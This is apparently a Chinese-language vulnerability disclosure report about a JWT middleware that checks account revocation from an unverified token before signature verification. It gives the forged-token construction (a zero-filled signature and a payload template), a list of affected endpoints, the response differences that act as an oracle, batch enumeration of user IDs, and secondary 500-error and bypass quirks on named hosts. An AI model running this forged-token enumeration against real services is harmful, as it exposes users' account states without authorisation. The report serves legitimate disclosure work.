## 漏洞定性
鉴权中间件在 RS256 验签【之前】就用未验签 JWT payload 的 user_id 查账号吊销状态，按状态返回可区分的 401：disabledReasonId=7（已登出/logout）、=1（已改密）、=4（已超时）。攻击者用任意 256 字节全零签名伪造 token 即可匿名对线性 uid 空间逐号判定账号生命周期状态（跨 /api/user/is-auth、pay-session-withdrawal、pay-session-deposit、/api/v2/data-export/categories、/api/user/preferences/get 等认证中间件端点生效；公开配置端点不生效）。属 sign-before-verify claim trust 系统性缺陷 + 账号状态预言机。

## 前置条件
- 零凭据。伪造 token：header 任意（RS256/none/等皆可，服务端不走到验签），payload {"user_id":<目标uid>,...}，signature = base64url(256 字节全零)。
- 基线对照需一个自有一次性账号（经 ALTCHA PoW 挑战匿名注册获得），用于制造真实吊销事件。

## 伪造 token 构造
Z = base64url(b"\x00"*256)
token = base64url(header) + "." + base64url(payload) + "." + Z
payload = {"iat":1.0,"exp":9999999999.0,"type":"auth","user_id":<uid>,"sub":str(uid),"role":"user","realm":"user"}
（实测 header 改成 RS256 / none / HS256 / 无 alg / 空对象结果全同）

## 复现/判据
1) 活跃账号或不存在 uid → 伪造 token 返回与匿名相同的 200/262B 匿名信封（{"isAuth":false,...}）——伪造不授予任何身份。
2) 对同一份逐字节不变的伪造 token：目标 uid 被真实登出后，响应由 200/262B 翻为 401/260B：
   {"apiErrorCode":32,...,"message":"...your session is expired by logout","data":{...,"disabledReasonId":7,...}}
3) 换 user_id 读第二种/第三种状态：
   disabledReasonId=1 → "your password is changed"（已改密）
   disabledReasonId=4 → "session is expired by timeout"（已超时）
4) 只认 user_id：仅 user_id=<uid> 生效；sub=<uid> 单独不生效；user_id=null/缺失/小数 → 匿名信封。
5) 批量：对 uid=1..60 逐号发同一伪造 token（~0.5s/请求）可稳定判定各 uid 的吊销状态。

## 对照与边界
- 公开配置端点（/api/v2/status、/api/v2/rev2/configurations、/api/data/get-currencies）带与不带伪造 token 响应 sha 逐字节相同 → 预言机只挂在认证中间件。
- 活跃账号与不存在 uid 无法区分（都回匿名信封）→ 泄露的是「吊销状态」而非「账号是否存在」。
- 次生：payload 加非数字 realIssueAt 会让吊销判定短路（401→200）；realIssueAt 设为数字字符串 "1"/"true" 在已吊销账号上触发 HTTP 500 并回显 sentryEventId。
- 同后端镜像 platform.safecasino1.com 逐项同结果。

## 失败常见原因
- 建错 payload：user_id 必须是整数（或数字字符串）；用 sub 不生效。
- 签名没置零/格式错：签名段任意都行，但必须是三段式合法 base64url 结构。
- 期望拿到 isAuth:true：本预言机不构成认证绕过（186 组变异无一进入 isAuth:true）。

## 证伪条件
伪造 token 下 user_id=已吊销账号回 200/262、或活跃/不存在账号回 401、或响应与 user_id 无关、或去掉 user_id 仍 401 —— 任一成立则结论不成立。